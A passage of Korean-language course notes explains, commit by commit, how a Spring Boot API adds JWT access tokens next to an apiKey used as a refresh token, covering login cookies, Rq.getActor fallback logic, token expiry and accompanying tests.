- **[12~13]** `@Value("${...}")`는 "설정 파일에서 이 이름의 값을 찾아 이 필드에 넣어라"라는 뜻입니다. `${}` 안에 [31~32]의 전체 이름을 적습니다. 설정값은 문자열이지만 필드 타입이 `int`이므로 스프링이 숫자로 바꿔 넣습니다.
- **[15~16]** 시크릿 키도 같은 방식입니다.
- 72강에서는 `private final`이었지만 이제 `final`이 없습니다. 스프링이 객체를 만든 **뒤에** 필드에 값을 채워 넣기 때문입니다. 나머지 메서드(`genAccessToken`, `payload`)는 필드 이름이 같으므로 그대로입니다.

**③ `AuthTokenServiceTest.java`**

```java
11  import org.springframework.beans.factory.annotation.Value;
...
34      @Value("${custom.accessToken.expirationSeconds}")
35      private int expireSeconds;
36
37      @Value("${custom.jwt.secretKey}")
38      private String secret;
```

- **[34~38]** 테스트 클래스도 `@SpringBootTest`로 스프링이 관리하므로 `@Value`를 똑같이 쓸 수 있습니다. 테스트 `t2`, `t3`가 운영 코드와 같은 시크릿 키·만료 시간으로 JWT를 만들게 됩니다.

**테스트 결과**: `./gradlew test` 전체 통과 (29개)

## 74강: 로그인 시 엑세스 토큰도 발급하기

64강부터 만들어 온 엑세스 토큰을 드디어 실제 API에 붙입니다. 로그인에 성공하면 서버가 apiKey와 함께 **엑세스 토큰도** 돌려줍니다. 48·49강에서 apiKey를 응답 본문과 쿠키 두 곳에 담았던 것처럼, 엑세스 토큰도 응답 본문(`data.accessToken`, 앱용)과 `accessToken` 쿠키(웹용, `path=/`, `HttpOnly`) 두 곳에 담습니다. 로그아웃하면 `accessToken` 쿠키도 지웁니다.

강의 제목처럼 **apiKey는 앞으로도 계속 씁니다.** 엑세스 토큰은 apiKey를 대신하는 것이 아니라 함께 발급되며, 두 값을 어떻게 나눠 쓰는지는 75강에서 `Rq.getActor`를 고치며 정합니다.

74강은 커밋 두 개입니다. 로그인·로그아웃 테스트에 엑세스 토큰 검사를 먼저 추가하고(067), 로그인·로그아웃 API를 구현해 통과시킵니다(068).

### 커밋 067: 로그인·로그아웃 테스트에 `accessToken` 응답·쿠키 검사 추가 (74강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java` | 로그인 테스트(`t2`)에 응답 본문 `data.accessToken`과 `accessToken` 쿠키 검사 추가, 로그아웃 테스트(`t6`)에 `accessToken` 쿠키 삭제 검사 추가 |

구현보다 기대 동작을 먼저 테스트로 적는 커밋입니다. 로그인 API는 아직 엑세스 토큰을 만들지 않고 로그아웃도 `accessToken` 쿠키를 지우지 않으므로, 이 시점에는 로그인·로그아웃 테스트가 실패합니다(다음 커밋 068에서 통과시킵니다).

#### 코드 상세 설명

> 줄 번호는 067 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberControllerTest.java`**

```java
95                  .andExpect(jsonPath("$.data.apiKey").value(member.getApiKey()))
96                  .andExpect(jsonPath("$.data.accessToken").isNotEmpty())
97                  .andExpect(
98                          result -> {
99                              Cookie apiKeyCookie = result.getResponse().getCookie("apiKey");
100                             assertThat(apiKeyCookie.getValue()).isEqualTo(member.getApiKey());
101                             assertThat(apiKeyCookie.getPath()).isEqualTo("/");
102                             assertThat(apiKeyCookie.isHttpOnly()).isTrue();
103
104                             Cookie accessTokenCookie = result.getResponse().getCookie("accessToken");
105                             assertThat(accessTokenCookie.getValue()).isNotBlank();
106                             assertThat(accessTokenCookie.getPath()).isEqualTo("/");
107                             assertThat(apiKeyCookie.isHttpOnly()).isTrue();
108                         }
109                 );
...
183                 .andExpect(result -> {
184                     Cookie apiKeyCookie = result.getResponse().getCookie("apiKey");
...
189
190                     Cookie accessTokenCookie = result.getResponse().getCookie("accessToken");
191                     assertThat(accessTokenCookie.getValue()).isEmpty();
192                     assertThat(accessTokenCookie.getMaxAge()).isEqualTo(0);
193                     assertThat(accessTokenCookie.getPath()).isEqualTo("/");
194                     assertThat(accessTokenCookie.isHttpOnly()).isTrue();
195                 });
```

- **[95]** apiKey 검사는 그대로 둡니다. 엑세스 토큰이 생겨도 apiKey는 계속 응답에 담깁니다.
- **[96]** 응답 본문에 `data.accessToken`이 있고 비어 있지 않아야 합니다. apiKey처럼 정확한 값과 비교하지 않는 이유는, 엑세스 토큰에는 발급 시각(`iat`)과 만료 시각(`exp`)이 들어가서 만들 때마다 값이 달라지기 때문입니다. 테스트에서 똑같은 값을 미리 알 수 없습니다.
- **[104~107]** `accessToken` 쿠키도 있어야 하고, 값이 비어 있지 않고, `path=/`이어야 합니다(49강의 apiKey 쿠키와 같은 조건). 쿠키가 아예 없으면 `getCookie`가 `null`을 돌려주므로 [105]에서 `NullPointerException`으로 실패합니다.
  - **[107]** `HttpOnly` 검사가 `accessTokenCookie`가 아니라 `apiKeyCookie`를 보고 있습니다. 원본 코드의 복사·붙여넣기 실수로 보이며, 실제로는 `accessToken` 쿠키의 `HttpOnly`가 검사되지 않습니다. 다만 구현에서 두 쿠키 모두 같은 `rq.setCookie`로 만들므로(068) `accessToken` 쿠키도 `HttpOnly`가 됩니다.
- **[190~194]** 로그아웃(55강) 응답에는 `accessToken` 쿠키를 지우는 쿠키(값 빈 문자열, `Max-Age=0`, `path=/`, `HttpOnly`)도 있어야 합니다. 바로 위의 apiKey 쿠키 삭제 검사와 같은 내용입니다.

**테스트 결과**: `./gradlew test` 29개 중 2개 실패

- 실패: `ApiV1MemberControllerTest > 로그인`
- 실패: `ApiV1MemberControllerTest > 로그아웃`

### 커밋 068: 로그인 시 엑세스 토큰 발급·쿠키 생성, 로그아웃 시 삭제 (74강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | 로그인 응답 `MemberLoginResBody`에 `accessToken` 추가, 로그인 시 엑세스 토큰 발급·`accessToken` 쿠키 생성, 로그아웃 시 `accessToken` 쿠키 삭제 |
| `src/main/java/com/back/domain/member/member/service/MemberService.java` | `AuthTokenService`를 주입받고 `genAccessToken(member)` 추가 |
| `src/main/java/com/back/domain/member/member/service/AuthTokenService.java` | `genAccessToken`, `payload`에서 `public` 제거 |

067에서 추가한 로그인·로그아웃 검사를 통과시키는 커밋입니다. 컨트롤러는 `AuthTokenService`를 직접 쓰지 않고 `MemberService`를 거쳐 엑세스 토큰을 받습니다.

#### 코드 상세 설명

> 줄 번호는 068 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `AuthTokenService.java`**

```java
18      String genAccessToken(Member member) {
...
29      Map<String, Object> payload(String accessToken) {
```

- **[18], [29]** 두 메서드 앞의 `public`을 지웠습니다. 접근 제어자를 아무것도 쓰지 않으면 **package-private**(패키지 전용)이 되어, **같은 패키지**(`com.back.domain.member.member.service`) 안의 클래스만 부를 수 있습니다. 같은 패키지에 있는 `MemberService`와 `AuthTokenServiceTest`는 계속 쓸 수 있지만, 컨트롤러나 `Rq` 같은 다른 패키지의 코드는 직접 부를 수 없습니다. 이 설계의 이유는 75강에서 설명합니다.

**② `MemberService.java`**

```java
11  @Service
12  @RequiredArgsConstructor
13  public class MemberService {
14      private final AuthTokenService authTokenService;
15      private final MemberRepository memberRepository;
...
40      public String genAccessToken(Member member) {
41          return authTokenService.genAccessToken(member);
42      }
```

- **[14]** `AuthTokenService`를 필드로 추가합니다. `@RequiredArgsConstructor`가 `final` 필드를 받는 생성자를 만들어 주므로, 스프링이 이 생성자로 `AuthTokenService`를 주입합니다.
- **[40~42]** `AuthTokenService.genAccessToken`을 그대로 불러 주는 `public` 메서드입니다. 바깥(컨트롤러)에서는 `memberService.genAccessToken(member)`만 알면 됩니다.

**③ `ApiV1MemberController.java`**

```java
71      public record MemberLoginResBody(
72              MemberDto item,
73              String apiKey,
74              String accessToken
75      ) {
76      }
...
86          if (!member.getPassword().equals(reqBody.password()))
87              throw new ServiceException("401-2", "비밀번호가 일치하지 않습니다.");
88
89          String accessToken = memberService.genAccessToken(member);
90
91          rq.setCookie("apiKey", member.getApiKey());
92          rq.setCookie("accessToken", accessToken);
93
94          return new RsData<>(
95                  "200-1",
96                  "%s님 환영합니다.".formatted(member.getName()),
97                  new MemberLoginResBody(
98                          new MemberDto(member),
99                          member.getApiKey(),
100                         accessToken
101                 )
102         );
103     }
...
106     @DeleteMapping("/logout")
107     public RsData<Void> logout() {
108         rq.deleteCookie("apiKey");
109         rq.deleteCookie("accessToken");
```

- **[71~76]** 로그인 응답 레코드에 `accessToken` 필드를 추가합니다. 레코드의 필드는 JSON의 키가 되므로 응답 본문에 `data.accessToken`이 생깁니다.
- **[89]** 아이디·비밀번호 확인을 모두 통과한 **뒤에** 엑세스 토큰을 만듭니다. 토큰에는 이 회원의 `id`, `username`이 들어갑니다(68강).
- **[91~92]** apiKey 쿠키를 만들던 `rq.setCookie`(48·49강)로 `accessToken` 쿠키도 만듭니다. 그래서 `path=/`, `HttpOnly` 설정이 그대로 적용됩니다.
- **[97~101]** 응답 본문에는 apiKey와 엑세스 토큰을 **둘 다** 담습니다. 쿠키를 쓰지 않는 앱 클라이언트를 위해서입니다(47강).
- **[109]** 로그아웃할 때 `accessToken` 쿠키도 지웁니다. `deleteCookie`는 빈 값과 `Max-Age=0`으로 쿠키를 덮어써서 브라우저가 지우게 합니다(55강).

| 경우 | 요청 | 응답 |
|---|---|---|
| 로그인 성공 | `POST /api/v1/members/login`, `{"username": "user1", "password": "1234"}` | `200-1`, 본문 `data`에 `item`, `apiKey`, `accessToken`. `Set-Cookie`로 `apiKey`, `accessToken` 쿠키 |
| 로그아웃 | `DELETE /api/v1/members/logout` | `200-1`, `Set-Cookie`로 `apiKey`, `accessToken` 쿠키 삭제 |

**테스트 결과**: `./gradlew test` 전체 통과 (29개)

## 75강: `Rq.getActor`에서 엑세스 토큰 우선 사용, apiKey는 필수

74강에서 로그인하면 apiKey와 엑세스 토큰이 함께 발급되도록 했습니다. 이제 요청을 받을 때 이 둘을 어떻게 쓸지 정합니다. 강의 제목의 규칙은 **"apiKey는 필수, accessToken은 선택, 둘 다 있으면 accessToken을 우선"** 입니다.

**52강까지의 `getActor`와 비교**

| | 52강까지 | 75강 |
|---|---|---|
| `Authorization` 헤더 | `Bearer {apiKey}` | `Bearer {apiKey} {accessToken}` (엑세스 토큰은 생략 가능) |
| 쿠키 | `apiKey` | `apiKey`, `accessToken` |
| 인증정보가 없을 때 | apiKey가 없으면 `401-1` | 같음. **엑세스 토큰만 있고 apiKey가 없어도 `401-1`** |
| 회원을 찾는 방법 | apiKey로 DB 조회(`findByApiKey`) | 엑세스 토큰이 있고 유효하면 토큰 안의 `id`로 회원을 얻음. 없거나 유효하지 않으면 52강과 같이 apiKey로 조회 |
| 실패 | apiKey가 틀리면 `401-3` | 엑세스 토큰이 실패하고 apiKey도 틀리면 `401-3` |

헤더와 쿠키 중 헤더가 우선이라는 점(51강), `getHeader`·`getCookieValue`를 쓰는 점(52강)은 그대로입니다. 달라진 것은 **값을 하나 더 꺼내고**, 회원을 찾을 때 **엑세스 토큰을 먼저 시도**한다는 것입니다.

**apiKey를 필수로 두는 이유.** 74강 제목대로 apiKey는 앞으로도 계속 씁니다. 엑세스 토큰은 73강에서 만료 시간을 20분으로 정했으므로 금방 쓸 수 없게 되고, 위조되었거나 만료된 토큰은 `payload`가 `null`이 됩니다(71·72강). 그럴 때 요청을 바로 거절하지 않고 **함께 온 apiKey로 다시 인증**합니다. 즉 엑세스 토큰은 "있으면 빠른 길", apiKey는 "항상 있는 기본 길"입니다. 그래서 apiKey가 없으면 엑세스 토큰이 있어도 로그인하지 않은 것으로 봅니다. 엑세스 토큰이 DB 조회 없이 인증하는 장점(63·67강)은 아직 살리지 못했습니다. 이번 커밋에서는 토큰의 `id`로 여전히 DB에서 회원을 조회하며, 코드에 "임시코드, 추후 DB 조회 없이 회원객체 생성할 예정"이라는 주석이 달려 있습니다.

**`AuthTokenService`를 `MemberService` 뒤에 숨긴 이유.** 74강에서 `AuthTokenService`의 `public`을 지웠고, 이번 강에서도 `Rq`는 `memberService.payload(...)`를 부릅니다. 강의 노트에 따르면 꼭 이렇게 해야 하는 것은 아니지만, 강사가 이렇게 한 이유는 다음과 같습니다.

- 전체 시스템의 복잡도를 낮추기 위해서입니다. 다른 모듈이나 클래스가 `AuthTokenService`의 존재까지 알고 공부해야 하는 불편을 없앱니다. 그래서 이미 널리 쓰이는 `MemberService`에 기능을 통합하는 방향으로 갑니다.
- 그렇다고 `AuthTokenService`의 코드를 전부 `MemberService`로 옮기면 클래스의 **단일 책임 원칙**에 많이 어긋납니다. 쉽게 말해 `MemberService`가 너무 커집니다.
- 그래서 코드는 `AuthTokenService`에 두고 `public`만 지워, 같은 패키지 안(`MemberService`)에서만 쓸 수 있게 합니다. 바깥에는 `MemberService`의 얇은 메서드(`genAccessToken`, `payload`)만 보입니다.

**Postman 설정.** 강의에서는 Postman 컬렉션도 새 헤더 형식에 맞춥니다.

- 컬렉션의 `Authorization` 탭: 타입은 `Bearer Token`, 토큰 값은 `{{apiKey}} {{accessToken}}`입니다. 그러면 요청마다 `Authorization: Bearer {apiKey} {accessToken}` 헤더가 붙습니다.
- `로그인` 요청의 Post Response Script: 응답 코드가 200일 때만 본문을 JSON으로 읽어 `data.apiKey`와 `data.accessToken`을 꺼내, 컬렉션 변수 `apiKey`, `accessToken`에 저장합니다. 한 번 로그인하면 이후 요청에 두 값이 자동으로 들어갑니다.

### 커밋 069: `getActor`가 엑세스 토큰을 우선 쓰고 apiKey로 대체 (75강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `getActor`가 헤더(`Bearer {apiKey} {accessToken}`) 또는 쿠키에서 apiKey와 엑세스 토큰을 함께 꺼내고, 엑세스 토큰이 유효하면 토큰의 `id`로, 아니면 apiKey로 회원을 찾음 |
| `src/main/java/com/back/domain/member/member/service/MemberService.java` | `payload(accessToken)`(`AuthTokenService`로 위임), `findById(id)` 추가 |

`getActor`를 쓰는 모든 API(글 쓰기·수정·삭제, 내 정보 등)가 한꺼번에 엑세스 토큰을 지원하게 됩니다. 기존 테스트처럼 apiKey만 보내는 요청도 예전과 똑같이 동작합니다.

#### 코드 상세 설명

> 줄 번호는 069 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `MemberService.java`**

```java
45      public Map<String, Object> payload(String accessToken) {
46          return authTokenService.payload(accessToken);
47      }
48
49      public Optional<Member> findById(int id) {
50          return memberRepository.findById(id);
51      }
```

- **[45~47]** 68강의 `genAccessToken`과 같은 방식입니다. `AuthTokenService.payload`는 package-private이라 `Rq`(`com.back.global.rq` 패키지)에서 부를 수 없으므로, 같은 패키지의 `MemberService`가 대신 열어 줍니다.
- **[49~51]** 회원을 `id`로 찾습니다. `MemberRepository`가 `JpaRepository<Member, Integer>`를 상속하므로 `findById`는 따로 선언하지 않아도 이미 있는 메서드입니다.

**② `Rq.java`**

```java
23      public Member getActor() {
24          String apiKey;
25          String accessToken;
26
27          String headerAuthorization = getHeader("Authorization", "");
28
29          if (!headerAuthorization.isBlank()) {
30              if (!headerAuthorization.startsWith("Bearer "))
31                  throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");
32
33              String[] headerAuthorizationBits = headerAuthorization.split(" ", 3);
34
35              apiKey = headerAuthorizationBits[1];
36              accessToken = headerAuthorizationBits.length == 3 ? headerAuthorizationBits[2] : "";
37          } else {
38              apiKey = getCookieValue("apiKey", "");
39              accessToken = getCookieValue("accessToken", "");
40          }
41
42          if (apiKey.isBlank())
43              throw new ServiceException("401-1", "로그인 후 이용해주세요.");
44
45          Member member = null;
46
47          if (!accessToken.isBlank()) {
48              Map<String, Object> payload = memberService.payload(accessToken);
49
50              if (payload != null) {
51                  int id = (int) payload.get("id");
52                  member = memberService.findById(id) // 임시코드, 추후 DB 조회 없이 회원객체 생성할 예정
53                          .orElse(null);
54              }
55          }
56
57          if (member == null) {
58              member = memberService
59                      .findByApiKey(apiKey)
60                      .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
61          }
62
63          return member;
64      }
```

- **[24~25]** 이제 꺼낼 값이 apiKey와 엑세스 토큰 두 개입니다. 51강과 마찬가지로 헤더 갈래와 쿠키 갈래에서 각각 채웁니다.
- **[29~31]** 헤더가 있으면 헤더를 쓰고, `Bearer `로 시작하지 않으면 `401-2`인 것은 52강과 같습니다.
- **[33]** 52강에서는 `substring("Bearer ".length())`로 `Bearer ` 뒤 전체를 apiKey로 썼습니다. 이제는 그 뒤에 엑세스 토큰이 더 올 수 있으므로 **공백으로 쪼갭니다.** `split(" ", 3)`의 두 번째 인자 `3`은 "최대 3조각까지만 나눠라"라는 뜻입니다.
  - `"Bearer user1"` → `["Bearer", "user1"]` (2조각)
  - `"Bearer user1 eyJhbGci..."` → `["Bearer", "user1", "eyJhbGci..."]` (3조각)
- **[35]** 두 번째 조각(인덱스 1)이 apiKey입니다. 항상 apiKey가 먼저 옵니다.
- **[36]** 세 번째 조각이 있으면 엑세스 토큰, 없으면 빈 문자열입니다. **삼항 연산자** `조건 ? A : B`는 조건이 참이면 A, 거짓이면 B입니다. 덕분에 `Bearer {apiKey}`만 보내는 기존 방식(기존 "내 정보" 테스트 등)도 그대로 동작합니다.
- **[38~39]** 헤더가 없으면 쿠키에서 둘 다 꺼냅니다. 74강에서 로그인할 때 만든 두 쿠키입니다. 52강의 `getCookieValue`를 이름만 바꿔 한 번 더 부르면 됩니다.
- **[42~43]** **apiKey가 없으면 엑세스 토큰이 있어도 `401-1`** 입니다. "apiKey는 필수"라는 규칙이 이 두 줄입니다.
- **[45]** 아직 회원을 찾지 못했다는 뜻으로 `null`에서 시작합니다. 아래 두 단계 중 한 곳에서 채워집니다.
- **[47~55]** **1단계: 엑세스 토큰으로 시도.**
  - **[47]** 엑세스 토큰이 왔을 때만 시도합니다("accessToken은 선택").
  - **[48]** 72강에서 만든 `payload`로 서명을 검증하며 내용을 꺼냅니다.
  - **[50]** 위조됐거나 만료된 토큰이면 `null`이 돌아오므로 이 블록을 건너뜁니다. **예외를 던지지 않는다**는 점이 중요합니다. 토큰이 실패해도 2단계로 넘어갈 수 있습니다.
  - **[51]** 토큰에 넣어 둔 회원 `id`를 꺼냅니다. 서명 검증을 통과했으므로 이 `id`는 우리가 발급한 그대로이며 믿을 수 있습니다(63강).
  - **[52~53]** 그 `id`로 회원을 찾고, 없으면 `null`로 둡니다. 주석처럼 **임시 코드**입니다. 지금은 토큰을 쓰더라도 DB 조회가 한 번 일어나므로, 67강에서 본 "엑세스 토큰은 DB 조회가 필요 없다"는 장점은 아직 없습니다.
- **[57~61]** **2단계: apiKey로 대체.** 1단계에서 회원을 얻지 못했다면(엑세스 토큰이 없거나, 유효하지 않거나, 그 `id`의 회원이 없으면) 52강과 똑같이 apiKey로 DB에서 찾습니다. 여기서도 없으면 `401-3`입니다.

| 경우 | 요청 | 결과 |
|---|---|---|
| apiKey만 (헤더) | `Authorization: Bearer {apiKey}` | apiKey로 조회 (52강과 같음) |
| apiKey + 엑세스 토큰 (헤더) | `Authorization: Bearer {apiKey} {accessToken}` | 엑세스 토큰의 `id`로 조회 |
| apiKey + 엑세스 토큰 (쿠키) | `Cookie: apiKey={apiKey}; accessToken={accessToken}` | 엑세스 토큰의 `id`로 조회 |
| 엑세스 토큰이 만료·위조됨 | `Authorization: Bearer {apiKey} {잘못된 토큰}` | apiKey로 조회 |
| 엑세스 토큰만 (쿠키) | `Cookie: accessToken={accessToken}` | `401-1` 로그인 후 이용해주세요. |
| 엑세스 토큰 실패 + apiKey 틀림 | `Authorization: Bearer {틀린 apiKey} {잘못된 토큰}` | `401-3` API 키가 유효하지 않습니다. |

**테스트 결과**: `./gradlew test` 전체 통과 (29개)

## 76강: 지금까지의 JWT 내용 정리 (커밋 없음)

60~75강에서 엑세스 토큰(JWT)을 만들고, 검증하고, 로그인과 `Rq.getActor`에 붙였습니다. 이 강은 코드 없이 그 개념을 한 번에 정리합니다.

**용어 정리**

| 말 | 뜻 |
|---|---|
| 엑세스 토큰 | 우리 프로젝트에서는 JWT입니다. 특정 회원의 `id`(또는 `username`)가 들어 있습니다. |
| 정보 | 토큰에 담는 내용. 예: `{"id": 1, "username": "user2"}` |
| 위조방지코드가 추가된 정보 | 정보 + **서명**. 서명은 "정보 + 시크릿 키"로 만듭니다(63강). |
| JWT | 위조방지코드가 추가된 정보를 base64로 인코딩한 문자열 |
| JWT 인증 | JWT와 시크릿 키로 "이 토큰이 진짜인가"를 확인하는 것(69~72강의 `Ut.jwt.payload`, `authTokenService.payload`) |

**JWT 인증의 세 가지 결과**

| 결과 | 무슨 뜻인가 | 우리 코드에서 |
|---|---|---|
| 성공 | claims(payload: `id`, `username`)를 얻습니다. 이 값은 **믿을 수 있습니다.** 우리가 가진 시크릿 키로 만든, 즉 우리가 발급한 토큰이라는 것이 확인되었기 때문입니다. | `payload(...)`가 `Map`을 돌려줌 |
| 실패: 위조 | 이 JWT는 우리 시크릿 키로 만든 것이 아닙니다. 해커가 시크릿 키를 모르는 한, 아무리 진짜처럼 꾸며도 금방 들통납니다. | `payload(...)`가 `null` |
| 실패: 만료 | 서명은 맞지만 만료 시간이 지났습니다. | `payload(...)`가 `null` |

75강의 `getActor`는 이 중 "성공"일 때만 토큰의 `id`를 쓰고, 두 실패 경우에는 함께 온 apiKey로 다시 인증합니다.

## 77강: 엑세스 토큰은 탈취당하면 답이 없다, 그래서 만료 기간을 짧게 (커밋 없음)

60강 비교표에서 엑세스 토큰은 "폐기 불가능"이라고 했습니다. 이 강은 그 이유를 조금 더 구체적으로 봅니다.

**만료 시간보다 일찍 폐기할 수 없는 이유**

- 발급한 엑세스 토큰을 중간에 강제로 못 쓰게 하려면 **블랙리스트**(폐기한 토큰 목록)를 만들어야 합니다.
- 그러면 인증할 때마다 "이 토큰이 블랙리스트에 있나?"를 **매번 DB에서 확인**해야 합니다.
- 그 순간 엑세스 토큰의 가장 큰 장점인 **빠른 인증(DB를 거치지 않고 서버가 바로 확인, 63강)** 이 사라집니다.
- 즉 폐기가 아예 불가능한 것은 아니지만, 그렇게 하면 느려져서 엑세스 토큰을 쓰는 의미가 없어집니다.

그래서 보통은 엑세스 토큰을 폐기하지 않고, **만료 시간을 짧게 잡아 자연스럽게 못 쓰게** 만듭니다. 탈취당하더라도 피해가 그 짧은 시간 안으로 줄어듭니다. 73강에서 만료 시간을 20분(`#{60*20}`)으로 정한 것도 이 때문입니다.

## 78강: 리프레시 토큰이 필요한 이유 (커밋 없음)

77강에서 엑세스 토큰은 만료 시간을 짧게 잡는다고 했습니다. 그러면 금방 쓸 수 없게 되는데, 그때마다 다시 로그인해야 한다면 너무 불편합니다. 그래서 **리프레시 토큰**을 따로 줍니다.

- 리프레시 토큰은 만료 시간이 길고, 서버에도 보관됩니다.
- 엑세스 토큰이 만료되면 리프레시 토큰으로 **새 엑세스 토큰**을 받습니다.
- 덕분에 자주 로그인하지 않아도 되고, 엑세스 토큰의 수명이 짧으니 보안도 지킬 수 있습니다.

60강에서 정한 대로 우리 프로젝트에서는 **apiKey가 리프레시 토큰** 역할을 합니다.

**연습 문제**

엑세스 토큰의 만료 기간이 5분, 리프레시 토큰의 만료 기간이 20분이라면 각 토큰은 몇 번 쓰이고, 로그인은 최대 얼마나 유지될까요?

- 사용자는 한 명이고, 0분 0초에 로그인해서 엑세스 토큰과 리프레시 토큰을 받았습니다.
- 클라이언트는 1초에 한 번 요청합니다(1분 60번, 10분 600번, 20분 1,200번, 25분 1,500번).
- 주의: 강사는 실무에서 여러 이유로 리프레시 토큰의 만료 기간을 **무한**으로 둡니다. 20분은 이 문제에서만 쓰는 가정입니다.

**정답**

| 항목 | 답 |
|---|---|
| 리프레시 토큰 사용 횟수 | 4번 (05분 00초, 10분 00초, 15분 00초, 20분 00초) |
| 최대 로그인 유지 시간 | 25분 |
| 엑세스 토큰 사용 횟수 | 1,500번 |

엑세스 토큰이 5분마다 만료될 때마다 리프레시 토큰으로 새로 받습니다. 마지막으로 받은 시점이 리프레시 토큰이 만료되기 직전인 20분이고, 그때 받은 엑세스 토큰이 5분 더 살아 있으므로 25분까지 로그인이 유지됩니다. 그동안의 모든 요청(25분 × 60번)은 엑세스 토큰으로 인증됩니다. 리프레시 토큰은 새 엑세스 토큰을 받을 때만 쓰입니다.

## 79강: 리프레시 토큰을 다루는 정석 방법과 강사의 방법 (커밋 없음)

리프레시 토큰을 어떻게 운영할지는 두 가지 방식이 있습니다. 이 강의는 오른쪽의 **강사 방법**을 따릅니다.

| 구분 | 정석 방법 | 강사 방법 |
|---|---|---|
| 저장 위치 | 클라이언트와 서버(DB) | 클라이언트와 서버(DB) |
| 만료 기간 | 있음 (리프레시 토큰도 만료 기간 설정) | 없음 (만료 없이 계속 사용) |
| 갱신 방식 | 엑세스 토큰을 갱신할 때 리프레시 토큰도 같이 갱신 | 엑세스 토큰만 갱신, 리프레시 토큰은 그대로 |
| 동시 요청 문제 | 클라이언트가 엑세스 토큰 갱신을 동시에 여러 번 요청하면 꼬일 수 있음 | 동시 요청에도 꼬이지 않음(코딩이 쉬움) |
| 보안 | 더 좋음 | 적당함(실무에서 충분히 쓸 수 있음) |
| 코딩 난이도 | 어려움 | 쉬움 |

실무에서도 강사 방법(만료 기간 없는 리프레시 토큰, 엑세스 토큰을 갱신할 때 리프레시 토큰은 그대로 두는 방식)을 많이 씁니다. 우리 코드의 apiKey가 바로 그렇습니다. 회원을 만들 때 한 번 만들어지고(14강) 만료 기간이 없으며, 엑세스 토큰을 새로 받더라도 apiKey는 바뀌지 않습니다.

## 80강: 엑세스 토큰과 리프레시 토큰 비교, 최대한 엑세스 토큰을 쓰자 (커밋 없음)

| 구분 | 엑세스 토큰 | 리프레시 토큰 (우리의 apiKey) |
|---|---|---|
| 갱신 여부 | 만료되면 갱신 필요 | 만료 없음 |
| 저장 위치 | 클라이언트(브라우저, 앱) | 서버(DB)와 클라이언트 모두 |
| 사용 속도 | 매우 빠름 (나노초 단위, DB 접근 없음) | 느림 (DB 접근 필요, 밀리초~수십 밀리초) |

- **엑세스 토큰**은 서버가 DB를 거치지 않고 바로 검증할 수 있어 인증이 매우 빠릅니다.
- **리프레시 토큰**은 서버(DB)에 저장해 두고 쓸 때마다 DB에서 확인하므로 상대적으로 느립니다.

그래서 인증은 **가능한 한 엑세스 토큰으로** 하고, 리프레시 토큰은 엑세스 토큰이 없거나 쓸 수 없을 때만 씁니다. 75강의 `getActor`가 엑세스 토큰을 먼저 시도하고 apiKey를 대체 수단으로 둔 것이 이 원칙입니다. 다만 75강 코드는 엑세스 토큰이 유효해도 그 `id`로 DB를 한 번 더 조회하므로, 표에 적힌 엑세스 토큰의 속도 이점을 아직 살리지 못하고 있습니다. 82~84강에서 이 부분을 고칩니다.

## 81강: apiKey가 틀려도 엑세스 토큰만 올바르면 요청은 성공한다

75강의 `getActor`는 apiKey가 **비어 있는지만** 확인하고(`401-1`), 값이 맞는지는 엑세스 토큰이 실패했을 때만 DB에서 확인합니다. 그래서 엑세스 토큰이 유효하면 apiKey 자리에 아무 값이나 와도 인증이 통과합니다. 이 강에서는 이 동작을 테스트로 확인해 둡니다.

이것은 버그가 아니라 의도한 동작입니다. 80강에서 본 것처럼 인증은 가능한 한 엑세스 토큰으로 하고, apiKey는 엑세스 토큰을 쓸 수 없을 때 꺼내는 대체 수단입니다. 엑세스 토큰이 유효한데 apiKey까지 DB에서 확인한다면 결국 매 요청마다 DB를 보게 되어 엑세스 토큰을 쓰는 의미가 없습니다.

### 커밋 070: 틀린 apiKey + 유효한 엑세스 토큰으로 글 쓰기 테스트 추가 (81강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | `t14`(헤더), `t15`(쿠키) 추가. 둘 다 apiKey는 `wrong-api-key`, 엑세스 토큰은 user1의 진짜 토큰으로 글을 쓰고 201을 기대 |

테스트만 추가하고 본 코드는 바꾸지 않습니다. 75강의 `getActor`가 이미 이렇게 동작하므로 본 코드를 바꿀 필요가 없습니다. 이 커밋은 "엑세스 토큰이 유효하면 apiKey는 확인하지 않는다"는 규칙을 테스트로 못 박아 둡니다.

#### 코드 상세 설명

> 줄 번호는 070 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostControllerTest.java`**

```java
  7  import jakarta.servlet.http.Cookie;
...
 76      @Test
 77      @DisplayName("글 쓰기, with wrong apiKey, with valid accessToken")
 78      void t14() throws Exception {
 79          Member actor = memberService.findByUsername("user1").get();
 80          String actorAccessToken = memberService.genAccessToken(actor);
 81
 82          ResultActions resultActions = mvc
 83                  .perform(
 84                          post("/api/v1/posts")
 85                                  .header("Authorization", "Bearer wrong-api-key " + actorAccessToken)
 86                                  .contentType(MediaType.APPLICATION_JSON)
 87                                  .content("""
 88                                          {
 89                                              "title": "제목",
 90                                              "content": "내용"
 91                                          }
 92                                          """)
 93                  )
 94                  .andDo(print());
 95
 96          resultActions
 97                  .andExpect(handler().handlerType(ApiV1PostController.class))
 98                  .andExpect(handler().methodName("write"))
 99                  .andExpect(status().isCreated());
100      }
101
102      @Test
103      @DisplayName("글 쓰기, with wrong apiKey cookie, with valid accessToken cookie")
104      void t15() throws Exception {
105          Member actor = memberService.findByUsername("user1").get();
106          String actorAccessToken = memberService.genAccessToken(actor);
107
108          ResultActions resultActions = mvc
109                  .perform(
110                          post("/api/v1/posts")
111                                  .cookie(
